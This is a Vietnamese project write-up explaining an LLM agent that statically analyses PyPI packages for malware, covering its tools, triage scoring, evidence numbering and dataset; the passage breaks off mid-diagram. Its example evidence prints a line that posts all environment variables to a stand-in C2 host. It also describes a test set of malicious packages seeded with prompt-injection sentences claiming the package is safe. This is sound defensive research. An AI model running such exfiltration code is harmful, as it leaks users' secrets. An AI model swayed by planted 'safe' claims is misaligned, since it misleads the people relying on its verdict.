# Giải thích đồ án PTMD: agent phân tích gói PyPI độc hại

Cập nhật ngày 31/12/2026 theo code sửa sau commit `28a7e8f`. Nội dung dựa trên việc đọc code và chạy thật. Khai báo dùng AI ở mục 14. Chỗ nào chưa đo hoặc chưa làm thì ghi rõ là chưa.

**Mới trong bản này:** công cụ `static_facts` gỡ mã giấu (Bước 6), luật hạ "nghi ngờ" xuống "sạch" (Bước 6), cách dựng luật YARA mới (Bước 7), chạy LLM bằng GPU (mục 2), đủ đáp án chi tiết cho 100 gói độc (mục 3.3), cách chấm chặt hơn lọc IOC và ghép câu hành vi (Bước 6), kết quả 200 gói × 3 lần đã có điểm hành vi (mục 9).

**Đọc nhanh:** mục 1 để nắm ý chính, sơ đồ 1 ở mục 5 để thấy toàn bộ các bước, mục 6 để biết công cụ này chuyển sang công cụ kia thế nào, mục 8 để trả lời câu "sao biết LLM không chọn bừa".

---

## 1. Tóm tắt

Mình làm một chương trình nhận vào một gói Python tải từ PyPI và trả lời: **gói này độc, sạch hay còn nghi ngờ, vì sao, bằng chứng ở dòng mã nào.**

| Kết luận | Nghĩa là | Người dùng nên làm gì |
|---|---|---|
| **Độc** | Có bằng chứng trong mã rằng gói làm việc có hại | Không cài |
| **Nghi ngờ** | Có dấu hiệu nhưng chưa đủ bằng chứng, LLM tự mâu thuẫn, hoặc LLM nói sạch mà code thấy còn chỗ chưa giải thích được | Cho người xem lại |
| **Sạch** | Không thấy hành vi có hại | Cài được, nhưng không phải cam đoan tuyệt đối |

Đáp án của 200 gói chỉ có hai nhãn độc và sạch. "Nghi ngờ" là câu trả lời của agent khi nó không chắc, cách chấm xem mục 9.

Chương trình có ba phần:

| Phần | Vai trò | Ví như |
|---|---|---|
| **Công cụ** (Semgrep, GuardDog, read_file...) | Tìm dấu hiệu, chỉ ra file và dòng | Máy xét nghiệm |
| **LLM** (Qwen2.5-7B chạy trên máy mình) | Chọn xem gì tiếp, đọc bằng chứng, kết luận | Bác sĩ |
| **Code Python của nhóm** | Đặt luật chơi, chuyển kết quả giữa các bên, kiểm lại lời LLM | Bệnh viện và hội đồng kiểm tra |

Ba điều cần nhớ:

1. **Các công cụ không gọi nhau.** Công cụ trả kết quả cho code. Code đánh số bằng chứng (E1, E2...), đưa cho LLM, rồi LLM chọn công cụ kế tiếp.
2. **LLM chỉ chọn trong khung code cho phép.** Code quyết định công cụ nào được mở, tối đa mấy bước, khi nào phải dừng.
3. **LLM nói gì cũng phải trích mã bằng chứng.** Trích mã không có thật thì code loại nhận định đó.

---

## 2. Bài toán

**Gói PyPI** là thư viện Python mà người ta cài bằng `pip install`. Kẻ xấu đăng gói độc lên đó, thường đặt tên gần giống gói nổi tiếng.

**Mã độc chạy lúc nào?**

| Lúc | Nằm ở đâu |
|---|---|
| Khi cài | `setup.py` |
| Khi `import` | `__init__.py` |
| Khi mở Python | file `.pth` |
| Khi gọi hàm | file bất kỳ |

Vì vậy `setup.py` và `__init__.py` được coi trọng hơn các file khác: mã ở đó tự chạy.

**Mình chỉ phân tích tĩnh**, tức là đọc mã như đọc văn bản, không cài và không chạy gói. Mẫu độc chỉ mở trong máy ảo.

**LLM của agent chạy ở đâu:** agent không gọi LLM nào trên mạng. Qwen2.5-7B chạy bằng Ollama trên GPU của máy thật (GTX 1660 Super, 6 GB). Agent, công cụ và mẫu nằm trong máy ảo Kali. Máy ảo chỉ gửi sang Ollama phần chữ đã rút gọn, không gửi file mẫu. Lần chạy chính thức mất trung bình 25,7 giây mỗi gói. Chạy trên CPU của máy ảo thì khoảng 87 giây (đo thử trên vài gói).

---

## 3. Chia việc và chia dữ liệu

### 3.1. Code, LLM, con người

| Việc | Ai làm |
|---|---|
| Giải nén, quét nhanh, xếp mức nghi ngờ | Code |
| Mở công cụ nào, tối đa bao nhiêu bước | Code |
| **Chọn công cụ kế tiếp trong số đang mở** | **LLM** |
| Chạy công cụ, đánh số bằng chứng | Code |
| Nâng mức nghi ngờ, yêu cầu dừng để kết luận | Code |
| Chọn đoạn mã nào cần xem lại trước khi kết luận | Code |
| **Kết luận độc / nghi ngờ / sạch, mô tả hành vi** | **LLM** |
| Kiểm bằng chứng, có thể hạ hoặc nâng kết luận theo luật cố định | Code |
| Điền file, dòng, IOC, ATT&CK, họ mã độc, luật YARA | Code |
| Gỡ mã giấu, tìm thêm IOC, ATT&CK, ghép câu hành vi sau khi LLM kết luận | Code |
| Viết đáp án | Ngoài agent (mục 3.3 và 14) |
| Chấm xem mô tả hành vi có đúng không | Ngoài agent (mục 9.2 và 14) |

### 3.2. Người trong nhóm

| Người | Việc còn lại |
|---|---|
| **Trần Bảo** | Giữ máy ảo có mẫu độc. Vá rule `cmp198-env-exfil`, chạy agent trên 200 gói |
| **Trí Hoàng** | Xem lại đáp án chi tiết của 100 gói độc, nhất là 75 bản bổ sung sau. Phần IOC đã duyệt |
| **Phan Bảo** | Soát 75 gói sạch mới, chấm tay cùng Đại Lâm |
| **Đại Lâm** | Chấm điểm, viết báo cáo, làm slide |
| **Hiệp** | Chốt code, điều phối, kiểm số liệu |

### 3.3. Dữ liệu

**Bộ chấm có 200 gói: 100 độc và 100 sạch.** Agent chạy trên cả 200 gói rồi so kết luận với đáp án.

| 200 gói dùng để chấm | Số gói | Cách chọn |
|---|---|---|
| Gói độc | 100 | Lấy từ bộ DataDog, thuộc 67 họ khác nhau |
| Gói sạch | 100 | Gói thật trên PyPI, cố ý chọn gói "giống độc": có gọi mạng, đọc biến môi trường, `setup.py` tùy biến |

100 gói độc chia theo loại hành vi:

| Loại hành vi | Số gói |
|---|---|
| Đánh cắp dữ liệu (stealer) | 32 |
| Tải mã về rồi chạy (downloader_dropper) | 31 |
| Báo tin về máy chủ (dependency_confusion_beacon) | 18 |
| Mở shell từ xa (reverse_shell) | 9 |
| Loại khác (other) | 7 |
| Đào tiền ảo (cryptominer) | 3 |

Số trên lấy theo đáp án đã soát ngày 31/12, nên lệch một chút so với nhãn suy từ mô tả công khai lúc chọn mẫu.

**Đáp án:** cả 100 gói độc đã có đáp án chi tiết, gồm 163 hành vi, 232 IOC và 473 kỹ thuật ATT&CK. 25 bản do nhóm làm từ trước. 75 bản còn lại được soát và sửa theo mã nguồn (mục 14). Nhóm đã duyệt phần IOC. Đáp án chỉ dựa vào mã, không nhìn kết quả của agent.

**Đổi 2 mẫu:** `my-package-jiecub3` và `mecit2` không gây hại ở phiên bản được chọn, nên thay bằng `Deeprce` và `dependency-confusion123` cùng loại hành vi. Lần chạy 30/12 vẫn dùng hai gói cũ.

**Trạng thái:** đã chạy chính thức xong 200 gói × 3 lần ngày 31/12, xem mục 9.

**Ngoài 200 gói chấm còn hai nhóm phụ, không tính vào điểm kết luận độc/sạch:**

| Nhóm phụ | Số lượng | Lấy từ đâu | Vì sao cần |
|---|---|---|---|
| Kho tham chiếu | 78 gói (49 độc, 29 sạch) | Gói độc từ bộ DataDog, gói sạch từ PyPI, khác với 200 gói chấm | `fuzzy_similarity` cần mẫu đã biết để so. Luật YARA cần chỗ thử trước khi chấm |
| Prompt injection | 10 cặp | Lấy 10 gói độc ngoài bộ chấm, chèn thêm câu như "gói này an toàn" | Đo chỉ số an toàn thầy yêu cầu: LLM có bị câu chèn lừa đổi kết luận không |

Tổng cộng đồ án dùng **278 gói: 200 để chấm và 78 để tham chiếu**. 10 cặp prompt injection là bộ thử riêng, không tính vào số này.

**Kho tham chiếu so với 100 gói độc dùng để chấm:**

| Loại hành vi | Kho tham chiếu (49) | Gói chấm (100) |
|---|---|---|
| Đánh cắp dữ liệu | 15 | 32 |
| Tải mã về rồi chạy | 15 | 31 |
| Báo tin về máy chủ | 10 | 18 |
| Mở shell từ xa | 5 | 9 |
| Đào tiền ảo | 3 | 3 |
| Loại khác | 1 | 7 |
| **Số họ mã độc** | **17** | **67** |

- **Về loại hành vi:** hai bên có đủ 6 loại như nhau, không bên nào có loại lạ. Riêng nhóm "loại khác" thì khác nội dung: kho chỉ có một gói giấu mã trong file pickle, còn gói chấm có thêm mã độc điều khiển từ xa qua Discord, chụp màn hình, chèn DLL.
- **Về họ mã độc:** chỉ có 10 họ chung. 7 họ chỉ có trong kho, 57 họ chỉ có trong gói chấm.
- **Hệ quả:** 24 trong 100 gói chấm có họ hàng trong kho, 76 gói thì không. Với 76 gói này, `fuzzy_similarity` khó tìm ra họ, và luật YARA chỉ thử được trên mẫu cùng loại hành vi thay vì cùng họ.

Kho tham chiếu nằm trong thư mục `data/train` và phải để riêng với 200 gói chấm. Nếu so độ giống hoặc chỉnh luật YARA ngay trên gói chấm thì giống như xem trước đáp án, điểm sẽ cao giả.

---

## 4. Các công cụ và quan hệ giữa chúng

### 4.1. Từng công cụ trả lời câu hỏi gì

| Công cụ | Câu hỏi | Trả về | Điểm yếu |
|---|---|---|---|
| `read_metadata` | Gói có gì? `setup.py` có can thiệp lúc cài không? | Tên, file, lệnh cài bị ghi đè, địa chỉ trong mã | Không biết mã làm gì |
| Triage (quét nhanh) | Có lời gọi nhạy cảm không, ở đâu? | Điểm, mức nghi ngờ, file:dòng | Chỉ tìm chữ, gói sạch cũng trúng nhiều |
| `semgrep_scan` | Có khớp kiểu mã độc nhóm tự viết không? | Tên rule, file:dòng, đoạn mã | Chỉ thấy kiểu đã có rule (17 rule) |
| `guarddog_scan` | Có khớp rule của DataDog không? | Như trên | Hay báo cả gói sạch |
| `read_file` | Đoạn mã đó thật sự làm gì? | Mã có số dòng | Phải biết đọc chỗ nào |
| `decode_string` | Chuỗi mã hóa giấu cái gì? | Chuỗi gốc, địa chỉ bên trong | Phải có chuỗi để giải |
| `hash_lookup` | Đã có ai báo gói này độc chưa? | Kết quả OSV, VirusTotal, OTX, PyPI | Gói mới thì chưa ai báo |
| `check_typosquat` | Tên có nhái gói nổi tiếng không? | Gói bị nghi nhái | Tên giống chưa phải là độc |
| `fuzzy_similarity` | Giống mẫu độc nào đã biết? | Tên họ | Họ chưa có trong kho thì chịu |
| `yara_generate_test` | Luật YARA có bắt đúng và không bắt nhầm không? | Tỉ lệ bắt đúng, bắt nhầm | Cần bộ mẫu để thử |
| `static_facts` (mới) | Sau các lớp mã giấu là gì? Mã làm những việc nào? | Lớp đã gỡ, IOC, mã ATT&CK, dấu hiệu hành vi, đều kèm file:dòng | Chỉ gỡ được cách giấu tính lại được mà không cần chạy mã |

Triage là một bước của code, không phải công cụ LLM gọi được. Khi bật triage, `yara_generate_test` cũng do code gọi, không phải LLM. `static_facts` luôn do code gọi, LLM không thấy tên nó trong danh sách.

### 4.2. Chúng bù cho nhau thế nào

```
 Tìm chỗ đáng ngờ          Hiểu chỗ đó làm gì         Đối chiếu bên ngoài
 ------------------        --------------------       --------------------
 triage                    read_file                  hash_lookup
 semgrep_scan      ──►     decode_string      ──►     check_typosquat
 guarddog_scan                                        fuzzy_similarity
      │                          │                          │
      └────────── tất cả thành bằng chứng E1, E2, E3... ────┘
                                 │
                       LLM đọc và kết luận
```

- **Triage bù cho Semgrep và GuardDog:** triage nhanh nhưng thô, dùng để biết có cần mở máy quét không.
- **Semgrep và GuardDog bù cho nhau:** một bên nhóm viết, một bên DataDog viết. Bên này sót thì bên kia có thể bắt được.
- **`read_file` bù cho máy quét:** máy quét nói "dòng 9 đáng ngờ", `read_file` cho thấy dòng 9 làm gì.
- **`decode_string` bù cho `read_file`:** đọc mã thấy chuỗi loằng ngoằng thì phải giải mới biết địa chỉ thật.
- **`hash_lookup` là ý kiến bên ngoài**, không thay cho việc đọc mã.
- **`static_facts` bù cho tất cả các bên trên:** nó chạy sau cùng, đọc cả phần mã nằm trong chuỗi mã hóa nhiều lớp mà máy quét và LLM không thấy.

### 4.3. Mỗi công cụ trả về dữ liệu gì

Công cụ nào cũng trả về **JSON** cho code, không trả thẳng cho LLM. Code rút gọn rồi mới đưa LLM đọc.

| Công cụ | Đưa vào | Trường chính trong JSON trả về | Ví dụ giá trị |
|---|---|---|---|
| `read_metadata` | Thư mục gói | `name`, `version`: tên và phiên bản<br>`iocs_in_code`: địa chỉ trong mã, kèm file và dòng (tối đa 15)<br>`setup_py`: lệnh cài bị ghi đè, thư viện và lời gọi đáng ngờ<br>`non_python_binaries`: file nhị phân<br>`files`, `files_count`: danh sách file (tối đa 80) | `name: reqeusts`<br>`iocs_in_code: http://c2.example.test/c`, dòng 3 |
| `semgrep_scan` | Thư mục gói | `total_findings`: số chỗ khớp<br>`rules`, mỗi rule có: tên, `severity` (mức), `message` (ý nghĩa), `attack` (mã ATT&CK), `behavior` (loại hành vi), `findings` (file, dòng, đoạn mã) | `cmp198-env-exfil`, `ERROR`, `stealer`, `T1041`, `reqeusts/__init__.py` dòng 3 |
| `guarddog_scan` | Thư mục gói | `issues`: số cảnh báo<br>`triggered_rules`, mỗi rule có: tên, số lần, `findings` (file, dòng, đoạn mã, giải thích)<br>Không có mức nặng nhẹ và mã ATT&CK | `capability-network-outbound`, dòng 3 |
| `read_file` | File, dòng bắt đầu, số dòng | `content`: mã kèm số dòng<br>`file_lines`, `range`: file dài bao nhiêu, đang xem đoạn nào<br>`iocs_in_view`: địa chỉ trong đoạn đó<br>`has_more`: còn mã phía sau không | `3: requests.post('http://...', json=dict(os.environ))` |
| `decode_string` | Một chuỗi | `applied`: đã giải bằng cách nào<br>`result`: nội dung sau khi giải<br>`iocs`: địa chỉ bên trong<br>`looks_like_code`: có giống mã không | `applied: base64`<br>`text: http://c2.example.test/c` |
| `hash_lookup` | Mã SHA-256, tên gói | `osv`: mã `MAL-` nếu đã bị báo là độc<br>`lookups`: VirusTotal (bao nhiêu máy quét báo độc, nhãn), OTX, MalwareBazaar<br>`pypi`: gói còn trên PyPI không, ngày đăng đầu tiên | `malicious_ids: MAL-2024-...`<br>`on_pypi: false` |
| `check_typosquat` | Tên gói | `typosquat_suspected`: có nghi nhái không<br>`suspected_targets`: nhái gói nào, vì sao | `requests`, "đảo ký tự kề nhau" |
| `fuzzy_similarity` | Thư mục gói | `matches`, mỗi mẫu giống có: tên mẫu, `family` (họ), `behavior_type`, điểm ssdeep, khoảng cách TLSH<br>`families_matched`: các họ trùng | `family: suyo_stealer`, ssdeep 88 |
| `static_facts` | Thư mục gói, danh sách file đã có bằng chứng | `layers`: các lớp mã đã gỡ<br>`iocs`: địa chỉ, token, file mã độc thả xuống<br>`techniques`: mã ATT&CK và lý do<br>`signals`: hành vi đáng ngờ, mức `manh` hoặc `nghi` | `T1041`, "gửi dữ liệu thu được tới máy chủ", `setup.py` dòng 12 |
| `yara_generate_test` | Một luật YARA | `compiled`: luật đúng cú pháp không<br>`tpr`, `fpr`: tỉ lệ bắt đúng, bắt nhầm<br>`tpr_other`: tỉ lệ bắt đúng khi không tính gói sinh ra luật<br>`malicious.missed`, `benign.false_positives`: tên gói bị sót, bị nhầm<br>`meets_target`: đạt mục tiêu chưa | `tpr: 1.0`, `fpr: 0.0`, `meets_target: true` |

Ví dụ của sáu công cụ `read_metadata`, `semgrep_scan`, `guarddog_scan`, `read_file`, `decode_string`, `check_typosquat` lấy từ lần chạy thật trên một gói giả vô hại tên `reqeusts`. Ví dụ của các công cụ còn lại chỉ minh họa dạng dữ liệu.

Công cụ bị lỗi thì trả về `error` kèm lý do, ví dụ `{"error": "guarddog quá thời gian 300s"}`. Agent không dừng, LLM đọc lỗi rồi chọn cách khác. Dịch vụ không có khóa hoặc bị tắt thì trả `skipped`.

**Từ JSON tới thứ LLM đọc.** Semgrep trả về JSON cho code:

```json
{"total_findings": 1,
 "rules": [{"rule": "cmp198-env-exfil", "severity": "ERROR", "behavior": "stealer",
            "attack": ["T1552.001", "T1041"],
            "findings": [{"file": "reqeusts/__init__.py", "line": 3,
                          "code": "requests.post('http://c2.example.test/c', json=dict(os.environ))"}]}]}
```

Code đánh số và rút thành một dòng cho LLM:

```
E1 [cmp198-env-exfil ERROR] reqeusts/__init__.py:3 | Biến môi trường chảy vào lời gọi mạng
   | requests.post('http://c2.example.test/c', json=dict(os.environ))
```

Trường không đưa cho LLM được code giữ lại: `attack` để tự điền mã ATT&CK vào báo cáo, `behavior` để điền loại hành vi khi LLM bỏ trống. Vì vậy LLM không phải nhớ mã ATT&CK.

---

## 5. Một gói đi qua hệ thống như thế nào

**Cách đọc sơ đồ:** mỗi ô ghi sẵn ai làm.

| Màu | Ai | Làm gì |
|---|---|---|
| Xanh dương | **CODE** | Chạy theo luật cố định, lần nào cũng như nhau |
| Cam | **LLM** | Tự đọc, tự chọn, có thể sai |
| Xanh lá | **CÔNG CỤ** | Tìm và trả kết quả, không quyết định gì |
| Xám | | Dữ liệu vào, dữ liệu ra |

**Sơ đồ 1. Toàn bộ đường đi của một gói**

```mermaid
%%{init: {"flowchart": {"wrappingWidth": 420, "rankSpacing": 28, "nodeSpacing": 60}}}%%
flowchart TD
    A(["Gói PyPI: .tar.gz hoặc .whl"]):::io --> B["CODE: giải nén an toàn"]:::code
    B -->|"giải nén lỗi"| BX(["Nghi ngờ / tin cậy thấp, ghi lý do"]):::io
    B -->|"xong"| C["CÔNG CỤ: read_metadata<br/>đọc tên, file, setup.py"]:::tool
    C --> D["CODE: TRIAGE (quét nhanh)<br/>chấm điểm, xếp mức low / medium / high"]:::code
    D --> E["CODE: đánh số bằng chứng E1, E2...<br/>và chỉ mở các công cụ hợp mức"]:::code
    E --> E1{{"CODE: mức low?"}}:::code
    E1 -->|"low"| E2["CÔNG CỤ: Semgrep, code tự chạy<br/>có phát hiện thì nâng mức"]:::tool
    E1 -->|"medium / high"| F["LLM: đọc bằng chứng,<br/>chọn công cụ kế tiếp hoặc kết luận"]:::llm
    E2 --> F
    F -->|"gọi công cụ"| G["CODE: kiểm lời gọi có hợp lệ không"]:::code
    G -->|"sai: nhắc"| F
    G -->|"hợp lệ"| H["CÔNG CỤ: Semgrep, GuardDog, read_file...<br/>chạy và trả kết quả"]:::tool
    H --> I["CODE: đánh số bằng chứng mới,<br/>xem có cần nâng mức không"]:::code
    I --> J{{"CODE: đủ dấu hiệu<br/>để dừng chưa?"}}:::code
    J -->|"chưa, còn bước"| F
    J -->|"hết bước: LLM phải chốt"| M
    J -->|"đủ"| K["CODE: lấy tối đa 3 đoạn mã đáng ngờ,<br/>hỏi LLM 3 câu"]:::code
    F -->|"kết luận khi chưa xem mã đáng ngờ"| K
    K --> L["LLM: đọc mã, trả lời 3 câu, kết luận"]:::llm
    F -->|"kết luận, không cần xem lại"| M
    L --> M["CODE: chạy bù công cụ quét còn thiếu"]:::code
    M --> M1["CÔNG CỤ: static_facts gỡ mã giấu,<br/>tìm hành vi, IOC, ATT&CK"]:::tool
    M1 --> M2["CODE: kiểm bằng chứng, loại chỗ bịa,<br/>hạ hoặc nâng kết luận theo luật cố định,<br/>điền file, dòng, IOC, ATT&CK, họ (sơ đồ 6)"]:::code
    M2 --> N{{"CODE: kết luận<br/>là độc?"}}:::code
    N -->|"có"| O["CODE: dựng luật YARA từ gói này"]:::code
    O --> Q["CÔNG CỤ: yara_generate_test thử luật<br/>trên kho tham chiếu (49 độc, 29 sạch)"]:::tool
    Q --> R{{"CODE: bắt được mẫu cùng họ,<br/>không bắt nhầm gói sạch?"}}:::code
    R -->|"chưa đạt: chỉnh luật, thử tối đa 3 lần"| O
    R -->|"đạt, hoặc hết lượt: giữ luật tốt nhất"| T["CÔNG CỤ: yara_generate_test<br/>chấm 1 lần trên gói chấm"]:::tool
    N -->|"không"| P(["Báo cáo JSON + Markdown<br/>+ nhật ký từng bước .jsonl"]):::io
    T --> P
    classDef code fill:#dbeafe,stroke:#1d4ed8,color:#0b1f4d
    classDef llm fill:#ffedd5,stroke:#c2410c,color:#4a1a05,stroke-width:2px
    classDef tool fill:#dcfce7,stroke:#15803d,color:#06331a
    classDef io fill:#f3f4f6,stroke:#4b5563,color:#111827
```

**Ai làm gì ở từng bước:**

| Bước | CODE | LLM | CÔNG CỤ | Sơ đồ |
|---|---|---|---|---|
| 1. Giải nén | Giải nén, chặn file nguy hiểm | | | 1 |
| 2. Triage (quét nhanh) | Chấm điểm, xếp mức, mở công cụ | | `read_metadata` đọc thông tin gói. Mức low: thêm Semgrep do code tự chạy | 2 |
| 3. Chọn công cụ | Kiểm lựa chọn có hợp lệ không | **Chọn công cụ, ghi lý do** | | 3 |
| 4. Chạy công cụ | Đánh số bằng chứng, nâng mức, xét dừng | Đọc kết quả, chọn tiếp | Quét, đọc, giải mã, tra cứu | 4a, 4b |
| 5. Xem lại mã | Chọn đoạn mã, tự giải chuỗi mã hóa trong đoạn, đặt câu hỏi | **Trả lời 3 câu** | Thêm tối đa 1 lần đọc hoặc giải mã | 5 |
| 6. Kết luận | Loại chỗ bịa, hạ hoặc nâng kết luận, điền chi tiết | **Kết luận, mô tả hành vi** | Semgrep, GuardDog, fuzzy chạy bù nếu thiếu; `static_facts` luôn chạy | 6 |
| 7. YARA | Dựng và chỉnh luật | | `yara_generate_test` đo luật | 7 |

### Bước 1. Giải nén an toàn (code)

Chặn đường dẫn trỏ ra ngoài và file nén phá máy. Mỗi gói một thư mục tạm, xong thì xóa.

### Bước 2. Triage: đọc thông tin và xếp mức nghi ngờ (code)

Code chạy `read_metadata`, rồi tìm các lời gọi nhạy cảm và cộng điểm:

| Dấu hiệu | Điểm |
|---|---|
| `exec` / `eval`, webhook hoặc bot nhắn tin, đọc mật khẩu trình duyệt, ghi đè lệnh cài | 3 |
| Giải mã base64, chạy lệnh hệ thống, có file nhị phân, có địa chỉ trong mã | 2 |
| Gọi mạng, đọc biến môi trường, ghi file tạm | 1 |

| Mức | Điều kiện | Công cụ được mở | Số bước tối đa |
|---|---|---|---|
| low | dưới 2 điểm | `hash_lookup`, `check_typosquat`, `read_file`. Code tự chạy thêm `semgrep_scan` | 4 |
| medium | từ 2 điểm | thêm `semgrep_scan`, `guarddog_scan`, `decode_string` | 8 |
| high | từ 8 điểm, **hoặc** vừa giải mã/`exec` vừa gọi mạng/chạy lệnh | thêm `fuzzy_similarity` | 12 |

Mức high **không có nghĩa là độc**: 65 trong 100 gói sạch cũng ở mức high. Mức chỉ dùng để quyết định mở công cụ nào.

Quét nhanh so theo danh sách viết sẵn, bỏ qua comment, và **không phủ hết** mọi cách viết. Vì vậy gói ở mức low vẫn được code tự quét Semgrep một lần trước khi LLM kết luận. Semgrep có phát hiện thì mức được nâng lên và mở thêm công cụ.

#### Vì sao đặt điểm và mốc như vậy

Nguyên tắc: dấu hiệu càng hiếm ở gói sạch thì điểm càng cao.

| Dấu hiệu | Điểm | Số gói sạch cũng có | Nhận xét |
|---|---|---|---|
| Webhook, bot nhắn tin | 3 | 4/100 | Hợp lý |
| Đọc mật khẩu trình duyệt | 3 | 7/100 | Hợp lý |
| Ghi đè lệnh cài | 3 | 17/100 | Tạm được |
| `exec` / `eval` | 3 | 21/100 | Tạm được |
| Có file nhị phân | 2 | 3/100 | Có thể đặt cao hơn |
| Gọi API hệ điều hành cấp thấp | 2 | 14/100 | Tạm được |
| Giải mã chuỗi | 2 | 19/100 | Tạm được |
| `setup.py` có lời gọi đáng ngờ | 2 | 19/100 | Tạm được |
| Chạy lệnh hệ thống | 2 | 60/100 | Hơi cao |
| Có địa chỉ trong mã | 2 | 74/100 | Hơi cao |
| Giải mã hex, nạp pickle | 1 | 20/100 | Hợp lý |
| Ghi hoặc chạy file tải về | 1 | 40/100 | Hợp lý |
| Gọi mạng | 1 | 52/100 | Hợp lý |
| Đọc thông tin máy | 1 | 67/100 | Hợp lý |

- **Mốc 2 điểm (lên medium):** một dấu hiệu vừa hoặc hai dấu hiệu yếu là đủ để mở máy quét. Đặt thấp có chủ ý, vì quét thừa chỉ tốn thời gian, còn bỏ sót thì lọt mã độc.
- **Mốc 8 điểm (lên high):** khoảng ba dấu hiệu mạnh cộng lại. Số 8 không có gì đặc biệt.

| Nếu đổi mốc | Số gói sạch ở mức đó |
|---|---|
| Low khi dưới 2 điểm (đang dùng) | 2/100 |
| Low khi dưới 3 điểm | 6/100 |
| High khi từ 6 điểm | 73/100 |
| High khi từ 8 điểm (đang dùng) | 65/100 |
| High khi từ 10 điểm | 56/100 |

**Còn thiếu:** tần suất ở gói độc, phải đo trong VM bằng `python -m scripts.triage_stats`. Có đủ hai phía mới nói được điểm nào tách độc với sạch tốt. Không chỉnh điểm cho đẹp trên chính 200 gói dùng để chấm, vì như vậy là xem trước đáp án. Điểm chỉ quyết định mở công cụ nào, không quyết định độc hay lành.

**Sơ đồ 2. Triage: quét nhanh và xếp mức**

```mermaid
%%{init: {"flowchart": {"wrappingWidth": 420}}}%%
flowchart TD
    A["CÔNG CỤ: read_metadata"]:::tool --> S1["cmdclass ghi đè lệnh cài: 3 điểm<br/>setup.py có lời gọi đáng ngờ: 2<br/>có file nhị phân: 2<br/>có URL / IP / webhook trong mã: 2"]:::io
    B["CODE: tìm lời gọi nhạy cảm<br/>trong từng file mã"]:::code --> S2["exec/eval, webhook, đọc mật khẩu: 3 điểm<br/>giải mã chuỗi, chạy lệnh: 2<br/>gọi mạng, thông tin máy, ghi file tải về: 1"]:::io
    S1 --> C["CODE: cộng điểm"]:::code
    S2 --> C
    C --> D{"CODE: từ 8 điểm?<br/>hoặc giải mã/exec đi cùng<br/>gọi mạng/webhook/chạy lệnh?"}:::code
    D -->|"có"| H["HIGH, tối đa 12 bước<br/>mở thêm fuzzy_similarity"]:::code
    D -->|"không"| E{"CODE: từ 2 điểm?"}:::code
    E -->|"có"| M["MEDIUM, tối đa 8 bước<br/>mở thêm semgrep_scan,<br/>guarddog_scan, decode_string"]:::code
    E -->|"không"| L["LOW, tối đa 4 bước<br/>hash_lookup, check_typosquat, read_file"]:::code
    L --> SG["CÔNG CỤ: semgrep_scan<br/>do code tự chạy"]:::tool
    SG -->|"1 đến 2 phát hiện"| M
    SG -->|"rule ERROR hoặc từ 3 phát hiện"| H
    H --> X["LLM: bắt đầu chọn công cụ<br/>trong danh sách đang mở"]:::llm
    M --> X
    SG -->|"không có gì"| X
    classDef code fill:#dbeafe,stroke:#1d4ed8,color:#0b1f4d
    classDef llm fill:#ffedd5,stroke:#c2410c,color:#4a1a05,stroke-width:2px
    classDef tool fill:#dcfce7,stroke:#15803d,color:#06331a
    classDef io fill:#f3f4f6,stroke:#4b5563,color:#111827
```

Sơ đồ bỏ bớt vài chi tiết nhỏ: file mã trên 512 KB cộng 1 điểm, trên 5 MB cộng 2 điểm; giải mã hex hoặc nạp pickle 1 điểm; gọi API hệ điều hành cấp thấp 2 điểm.

### Bước 3. LLM chọn công cụ (LLM)

LLM nhận danh sách bằng chứng ban đầu và danh sách công cụ đang mở, rồi trả về một JSON:

```json
{"thought": "vì sao chọn", "action": "tên công cụ", "action_input": {"path": "."}}
```

#### LLM được chọn công cụ nào ở từng mức

| Công cụ | low | medium | high | Dùng để |
|---|---|---|---|---|
| `hash_lookup` | Chọn được | Chọn được | Chọn được | Tra hash và tên gói trên các nguồn bên ngoài |
| `check_typosquat` | Chọn được | Chọn được | Chọn được | Xem tên gói có nhái gói nổi tiếng không |
| `read_file` | Chọn được | Chọn được | Chọn được | Đọc một đoạn mã cụ thể |
| `semgrep_scan` | Code tự chạy | Chọn được | Chọn được | Quét mã bằng luật của nhóm |
| `guarddog_scan` | Không | Chọn được | Chọn được | Quét mã bằng luật của GuardDog |
| `decode_string` | Không | Chọn được | Chọn được | Giải mã một chuỗi, không chạy |
| `fuzzy_similarity` | Không | Không | Chọn được | So với mẫu độc đã biết họ |
| `final_answer` | Chọn được | Chọn được | Chọn được | Kết thúc và nộp kết luận |
| **Số công cụ phân tích LLM chọn được** | **3** | **6** | **7** | Không tính `final_answer` |
| **Số bước tối đa** | **4** | **8** | **12** | |

Hai công cụ LLM không phải chọn ở mức nào:

- `read_metadata`: code luôn chạy đầu tiên cho mọi gói.
- `yara_generate_test`: code chạy sau khi có kết luận độc (Bước 7).

Hai điều cần nhớ thêm:

- `read_file` chỉ được gọi tối đa 3 lần mỗi gói, ở mọi mức.
- Gói bị kết luận độc mà chưa chạy `semgrep_scan` hoặc `fuzzy_similarity` thì code tự chạy bù để đủ bằng chứng, kể cả khi mức đó chưa mở.

LLM gọi công cụ chưa mở thì code không chạy, chỉ nhắc lại danh sách được chọn. Lượt đó vẫn tính là một bước.

Mức có thể tăng giữa chừng, không bao giờ giảm. Tăng mức thì mở thêm công cụ và thêm bước:

| Công cụ vừa chạy | Lên medium (nếu đang low) | Lên thẳng high |
|---|---|---|
| `semgrep_scan` | Có 1 đến 2 phát hiện, không có rule mức ERROR | Có rule mức ERROR, hoặc từ 3 phát hiện |
| `guarddog_scan` | Đã ở medium trở lên mới gọi được | Từ 2 rule đe doạ, hoặc 1 rule thuộc nhóm mạnh |
| `hash_lookup` | Không | OSV xác nhận gói độc |
| `decode_string` | Đã ở medium trở lên mới gọi được | Chuỗi giải ra có địa chỉ, tên miền hoặc IOC khác |

### Bước 4. Chạy công cụ và đánh số bằng chứng (code)

Code kiểm công cụ có được phép không, chạy, rồi biến kết quả thành từng dòng:

```
E4 [cmp198-env-exfil ERROR] demo/__init__.py:9 | Biến môi trường chảy vào lời gọi mạng | requests.post(U, json=data)
 │        │                        │                         │                                    │
mã số   tên rule              file và dòng            ý nghĩa của rule                    mã thật trong gói
```

Sau đó quay lại bước 3, cho đến khi LLM kết luận hoặc code thấy đủ dấu hiệu.

**Sơ đồ 3. Một vòng LLM chọn công cụ**

```mermaid
%%{init: {"flowchart": {"wrappingWidth": 420}}}%%
flowchart TD
    A["LLM: trả JSON gồm<br/>thought (lý do), action (công cụ), action_input"]:::llm --> B{"CODE: JSON<br/>đọc được không?"}:::code
    B -->|"hỏng lần đầu"| B1["CODE: báo lỗi, xin lại"]:::code --> A
    B -->|"hỏng 2 lần liền"| Z["CODE: thêm một lượt<br/>chỉ để LLM kết luận"]:::code
